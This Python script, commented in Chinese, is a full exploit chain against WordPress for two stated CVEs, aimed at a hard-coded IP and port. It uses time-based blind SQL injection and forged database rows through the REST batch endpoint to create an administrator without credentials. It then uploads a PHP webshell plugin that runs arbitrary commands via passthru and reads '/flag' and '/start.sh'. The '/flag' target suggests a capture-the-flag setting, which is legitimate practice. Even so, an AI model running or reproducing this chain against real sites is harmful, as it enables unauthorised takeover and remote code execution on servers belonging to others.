#!/usr/bin/env python3
# 复现 CVE-2026-63030 + CVE-2026-60137 完整链，录制原始 HTTP 报文 -> wire.log
import http.client, json, urllib.parse, base64, hashlib, secrets, sys, time
import io, zipfile, re, html, statistics

HOST = '110.42.47.164'
PORT = 32018
UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/126.0 Safari/537.36')
LOG = open('wire.log', 'w', encoding='utf-8', newline='\n')
STEP = [0]
PRIMER = 'http://:'
EMBED_ATTR = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
BATCH = '/wp-json/batch/v1'
BASE_T = [0.0]


def W(s):
    LOG.write(s)


def call(method, path, body=None, headers=None, label='', dump_body=True,
         dump_resp=True, quiet=False, timeout=240):
    STEP[0] += 1
    hdrs = [('Host', '%s:%d' % (HOST, PORT)), ('User-Agent', UA),
            ('Accept', '*/*'), ('Connection', 'close')]
    if headers:
        for k, v in headers.items():
            hdrs = [h for h in hdrs if h[0].lower() != k.lower()]
            hdrs.append((k, v))
    if body is not None:
        hdrs = [h for h in hdrs if h[0].lower() != 'content-length']
        hdrs.append(('Content-Length', str(len(body))))
    raw = '%s %s HTTP/1.1\r\n' % (method, path) + ''.join(
        '%s: %s\r\n' % (k, v) for k, v in hdrs) + '\r\n'
    if not quiet:
        W('\n########## [%03d] %s\n>>> ' % (STEP[0], label))
        W(raw)
        if body is not None:
            if dump_body:
                W(body.decode('utf-8', 'replace') + '\n')
            else:
                W('<binary %d bytes omitted>\n' % len(body))
    sh = {k: v for k, v in hdrs if k.lower() not in
          ('host', 'content-length', 'connection')}
    last = None
    for attempt in range(5):
        conn = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
        t0 = time.perf_counter()
        try:
            conn.request(method, path, body=body, headers=sh)
            r = conn.getresponse()
            data = r.read()
            el = time.perf_counter() - t0
            break
        except Exception as e:
            last = e
            conn.close()
            W('[retry %d] %s -> %s\n' % (attempt + 1, path[:60], type(e).__name__))
            time.sleep(2 + attempt * 2)
    else:
        raise last
    hh = {k.lower(): v for k, v in r.getheaders()}
    hh['set-cookie'] = '\n'.join(v for k, v in r.getheaders()
                                 if k.lower() == 'set-cookie')
    if not quiet:
        W('<<< HTTP/1.1 %d %s   (%.0f ms, %d bytes)\n'
          % (r.status, r.reason, el * 1000, len(data)))
        for k, v in r.getheaders():
            W('<<< %s: %s\n' % (k, v))
        if dump_resp:
            txt = data.decode('utf-8', 'replace')
            if len(txt) > 4000:
                txt = txt[:4000] + '\n...<truncated, total %d bytes>' % len(data)
            W('<<<\n' + txt + '\n')
    else:
        W('[%03d] %s -> %d %.0fms %dB\n' % (STEP[0], label, r.status, el * 1000, len(data)))
    conn.close()
    return r.status, hh, data, el


def envelope(ax):
    enc = urllib.parse.quote(ax, safe='')
    inner = {"requests": [
        {"method": "POST", "path": "///"},
        {"method": "GET", "path": "/wp/v2/users?author_exclude=" + enc},
        {"method": "GET", "path": "/wp/v2/posts"}]}
    return {"requests": [
        {"method": "POST", "path": "/v2/categories", "body": {"name": "x"}},
        {"method": "POST", "path": "///", "body": {"name": "x"}},
        {"method": "POST", "path": "/wp/v2/posts", "body": inner},
        {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}


def probe(ax, label, quiet=True):
    body = json.dumps(envelope(ax)).encode()
    return call('POST', BATCH, body, {'Content-Type': 'application/json'},
                label, quiet=quiet, dump_resp=False)


def detect():
    fast = statistics.median([probe('0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -',
                                 'SQLi baseline SLEEP(0)', False)[3] for _ in range(3)])
    slow = statistics.median([probe('0) OR (SELECT 1 FROM (SELECT SLEEP(4))x)-- -',
                                 'SQLi confirm  SLEEP(4)', False)[3] for _ in range(3)])
    BASE_T[0] = fast
    return fast, slow


def oracle(cond, unit=0.7):
    p = '0) OR (SELECT 1 FROM (SELECT IF((%s),SLEEP(%g),0))x)-- -' % (cond, unit)
    _s, _h, _d, el = probe(p, 'oracle: ' + cond[:80], True)
    return el > BASE_T[0] + unit * 0.6


def read_scalar(expr, maxlen=64, unit=0.7):
    v = "COALESCE((%s),'')" % expr
    lo, hi = 0, maxlen
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if oracle('CHAR_LENGTH(%s)>=%d' % (v, mid), unit):
            lo = mid
        else:
            hi = mid - 1
    out = ''
    for pos in range(1, lo + 1):
        a, b = 32, 126
        while a < b:
            mid = (a + b + 1) // 2
            if oracle('ASCII(SUBSTRING(%s,%d,1))>=%d' % (v, pos, mid), unit):
                a = mid
            else:
                b = mid - 1
        out += chr(a)
    return out


def read_int(q, unit=0.7):
    e = 'COALESCE((%s),0)' % q
    lo, hi = 0, 1
    while oracle('%s >= %d' % (e, hi), unit):
        lo, hi = hi, hi * 2
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if oracle('%s >= %d' % (e, mid), unit):
            lo = mid
        else:
            hi = mid - 1
    return lo


def hx(v):
    return '0x%s' % v.encode().hex() if v else "''"


def post_row(pid, content, title, status, name, parent, ptype):
    return ",".join((str(pid), "1", hx("2020-01-01 00:00:00"),
                     hx("2020-01-01 00:00:00"), hx(content), hx(title), "''",
                     hx(status), hx("closed"), hx("closed"), "''", hx(name),
                     "''", "''", hx("2020-01-01 00:00:00"),
                     hx("2020-01-01 00:00:00"), "''", str(parent), "''", "0",
                     hx(ptype), "''", "0"))


def rce_send(inner, label, quiet=False):
    payload = {"requests": [
        {"method": "POST", "path": PRIMER},
        {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": inner}},
        {"method": "POST", "path": "/batch/v1"}]}
    return call('POST', BATCH, json.dumps(payload).encode(),
                {'Content-Type': 'application/json'}, label, quiet=quiet)


def forge(rows, extra=(), label='forge', quiet=False):
    q = ("1) AND 1=0 UNION ALL SELECT " + " UNION ALL SELECT ".join(rows)
         + " -- -")
    inner = [{"method": "GET", "path": PRIMER},
             {"method": "GET", "path": "/wp/v2/widgets?" + urllib.parse.urlencode(
                 {"author_exclude": q, "per_page": -1, "orderby": "none",
                  "context": "view"})},
             {"method": "GET", "path": "/wp/v2/posts"}, *extra]
    return rce_send(inner, label, quiet=quiet)


def main():
    st, h, body, el = call('GET', '/', None, None, '0. 指纹识别')
    m = re.search(rb'name="generator" content="WordPress ([^"]+)"', body)
    print('[version]', m.group(1).decode() if m else '?')

    probe_body = {"requests": [
        {"method": "POST", "path": "///"},
        {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [
            {"method": "POST", "path": "///"},
            {"method": "GET", "path": "/wp/v2/posts"},
            {"method": "GET", "path": "/wp/v2/posts"}]}},
        {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
    call('POST', BATCH, json.dumps(probe_body).encode(),
         {'Content-Type': 'application/json'}, '1. 路由混淆探测（无认证）')

    fast, slow = detect()
    print('[detect] fast=%.3f slow=%.3f' % (fast, slow))

    token = secrets.token_hex(6)
    embed_urls = ['http://%s:%d/css-basics/?%s%d' % (HOST, PORT, token, i)
                  for i in range(3)]
    seed = ''.join('[embed width="500" height="750"]%s[/embed]' % u
                   for u in embed_urls)
    forge([post_row(0, seed, 'seed', 'publish', 'seed', 0, 'post')],
          label='2. UNION 写库：种下 oEmbed cache')

    print('[..] 读表前缀')
    tname = read_scalar("SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES "
                        "WHERE TABLE_SCHEMA=DATABASE() "
                        "AND RIGHT(TABLE_NAME,6)=0x5f706f737473 "
                        "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1", 64)
    prefix = tname[:-5]
    print('[prefix]', prefix)
    admin_id = read_int(
        "SELECT u.ID FROM `%susers` u JOIN `%susermeta` m ON m.user_id=u.ID "
        "WHERE m.meta_key=%s AND INSTR(m.meta_value,%s)>0 ORDER BY u.ID LIMIT 1"
        % (prefix, prefix, hx(prefix + 'capabilities'),
           hx('s:13:"administrator";b:1;')))
    print('[admin id]', admin_id)
    cache_ids = []
    for u in embed_urls:
        key = hashlib.md5((u + EMBED_ATTR).encode()).hexdigest()
        cache_ids.append(read_int(
            "SELECT ID FROM `%sposts` WHERE post_type=0x6f656d6265645f6361636865 "
            "AND post_name=0x%s ORDER BY ID DESC LIMIT 1"
            % (prefix, key.encode().hex())))
    print('[cache ids]', cache_ids)

    username = 'w2s_%s' % token
    password = 'W2s!%s' % secrets.token_urlsafe(15)
    email = '%s@wp2shell.local' % username
    outer = 1800000000 + secrets.randbelow(100000000)
    nav_id, inner_id = outer + 1, outer + 2
    changeset = json.dumps({
        "nav_menu_item[%d]" % nav_id: {
            "value": {"object_id": 0, "object": "", "menu_item_parent": 0,
                      "position": 0, "type": "custom", "title": "proof",
                      "url": "https://example.invalid/proof", "target": "",
                      "attr_title": "", "description": "proof",
                      "classes": "", "xfn": "", "status": "publish",
                      "nav_menu_term_id": 0, "_invalid": False},
            "type": "nav_menu_item", "user_id": admin_id}},
        separators=(",", ":"))
    poisoned = (
        post_row(0, '[embed width="500" height="750"]%s[/embed]' % embed_urls[1],
                 'trigger', 'publish', 'trigger', 0, 'post'),
        post_row(cache_ids[0], changeset, 'changeset', 'future',
                 secrets.token_hex(16), outer, 'customize_changeset'),
        post_row(outer, 'outer', 'outer', 'draft', 'outer', cache_ids[0], 'post'),
        post_row(cache_ids[1], '', 'cache', 'publish', 'cache', cache_ids[0], 'post'),
        post_row(nav_id, 'nav', 'nav', 'publish', 'nav', cache_ids[2],
                 'nav_menu_item'),
        post_row(cache_ids[2], 'parse', 'parse', 'parse', 'parse', inner_id,
                 'request'),
        post_row(inner_id, 'inner', 'inner', 'draft', 'inner', cache_ids[2], 'post'),
    )
    new_admin = {"username": username, "email": email,
                 "password": password, "roles": ["administrator"]}
    forge(poisoned, extra=[
        {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
        {"method": "POST", "path": "/wp/v2/users", "body": new_admin}],
        label='3. 伪造 changeset 提权 + 重入 parse_request，无凭据创建管理员')
    print('[admin]', username, password)

    # 登录（真实浏览器流程）
    st, h, body, el = call('GET', '/wp-login.php', None, None, '4a. 取 test cookie')
    tc = re.search(r'wordpress_test_cookie=([^;]+)', h.get('set-cookie', ''))
    tc = tc.group(1) if tc else 'WP%20Cookie%20check'
    form = urllib.parse.urlencode({
        'log': username, 'pwd': password, 'wp-submit': 'Log In',
        'redirect_to': 'http://%s:%d/wp-admin/' % (HOST, PORT),
        'testcookie': '1'}).encode()
    st, h, body, el = call(
        'POST', '/wp-login.php', form,
        {'Content-Type': 'application/x-www-form-urlencoded',
         'Cookie': 'wordpress_test_cookie=' + tc,
         'Referer': 'http://%s:%d/wp-login.php' % (HOST, PORT)},
        '4b. 登录新管理员')
    jar = {}
    for line in h.get('set-cookie', '').split('\n'):
        first = line.split(';')[0].strip()
        if '=' not in first:
            continue
        name, val = first.split('=', 1)
        name = name.strip()
        if name.startswith(('path', 'expires', 'domain', 'Max-Age',
                            'HttpOnly', 'secure', 'SameSite')):
            continue
        jar[name] = val.strip()
    cookie = '; '.join('%s=%s' % (k, v) for k, v in jar.items())
    W('\n########## [session] %s\n' % cookie)

    def sess(method, path, body=None, headers=None, label='', dump_body=True,
             dump_resp=True):
        hh = {'Cookie': cookie, 'Referer': 'http://%s:%d/wp-admin/' % (HOST, PORT)}
        if headers:
            hh.update(headers)
        return call(method, path, body, hh, label, dump_body=dump_body,
                    dump_resp=dump_resp)

    st, h, body, el = sess('GET', '/wp-admin/users.php', None, None,
                           '4c. 验证已登录')
    print('[login ok]', username.encode() in body)

    st, h, body, el = sess('GET', '/wp-admin/plugin-install.php?tab=upload',
                           None, None, '5a. 取插件上传 nonce')
    m = re.search(rb'name="_wpnonce" value="([^"]+)"', body)
    nonce = m.group(1).decode() if m else ''
    print('[nonce]', nonce)

    slug = 'wp2shell-%s' % secrets.token_hex(6)
    route = secrets.token_hex(12)
    marker = secrets.token_hex(12)
    php = ("<?php\n/*\nPlugin Name: %s\n*/\n"
           "add_action('rest_api_init', function () {\n"
           "  register_rest_route('wp2shell/v1', '/%s', array(\n"
           "    'methods' => 'POST', 'permission_callback' => '__return_true',\n"
           "    'callback' => function ($r) {\n"
           "      if ($r->get_param('rm')) {\n"
           "        require_once ABSPATH.'wp-admin/includes/plugin.php';\n"
           "        deactivate_plugins(plugin_basename(__FILE__), true);\n"
           "        @unlink(__FILE__);\n"
           "        return new WP_REST_Response(array(\n"
           "          'marker' => '%s', 'output' => 'WP2SHELL_REMOVED'));\n"
           "      }\n"
           "      ob_start(); passthru(base64_decode($r->get_param('c')).' 2>&1');\n"
           "      $o = ob_get_clean();\n"
           "      return new WP_REST_Response(array(\n"
           "        'marker' => '%s', 'output' => $o));\n"
           "    },\n  ));\n});\n"
           % (slug, route, marker, marker)).encode()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        z.writestr('%s/%s.php' % (slug, slug), php)
    zipdata = buf.getvalue()
    b = '----wp2shell%s' % secrets.token_hex(12)
    mp = b''.join((
        ('--%s\r\nContent-Disposition: form-data; name="_wpnonce"\r\n\r\n%s\r\n'
         % (b, nonce)).encode(),
        ('--%s\r\nContent-Disposition: form-data; name="_wp_http_referer"\r\n\r\n'
         '/wp-admin/plugin-install.php?tab=upload\r\n' % b).encode(),
        ('--%s\r\nContent-Disposition: form-data; name="pluginzip"; '
         'filename="%s.zip"\r\nContent-Type: application/zip\r\n\r\n' % (b, slug)).encode(),
        zipdata, ('\r\n--%s--\r\n' % b).encode()))
    st, h, body, el = sess('POST', '/wp-admin/update.php?action=upload-plugin',
                           mp, {'Content-Type': 'multipart/form-data; boundary=%s' % b},
                           '5b. 上传 webshell 插件（multipart %d 字节）' % len(mp),
                           dump_body=False)
    m = re.search(rb'href="([^"]*plugins\.php\?action=activate[^"]*)"', body)
    act = html.unescape(m.group(1).decode()) if m else ''
    print('[activate]', act)
    if act:
        sess('GET', urllib.parse.urljoin('/wp-admin/', act), None, None, '5c. 激活插件')

    shell = '/?rest_route=/wp2shell/v1/%s' % route

    def run_cmd(cmd, label=None):
        p = json.dumps({'c': base64.b64encode(cmd.encode()).decode()}).encode()
        st, h, d, el = call('POST', shell, p, {'Content-Type': 'application/json'},
                            label or ('6. 执行命令: ' + cmd))
        try:
            return json.loads(d).get('output', '')
        except Exception:
            return '<non-json> ' + d.decode('utf-8', 'replace')[:400]

    out = run_cmd('id; hostname; cat /flag', '6a. 执行命令 id / cat /flag')
    print('[out]\n' + out)
    out2 = run_cmd('ls -la /; cat /start.sh', '6b. 执行命令 ls / 与 start.sh')
    print('[out2]\n' + out2)

    call('POST', shell, json.dumps({'rm': '1'}).encode(),
         {'Content-Type': 'application/json'}, '7. 清理 webshell')

    W('\n########## [webshell php]\n' + php.decode())
    LOG.close()
    print('[done]')
    return 0


if __name__ == '__main__':
    sys.exit(main())
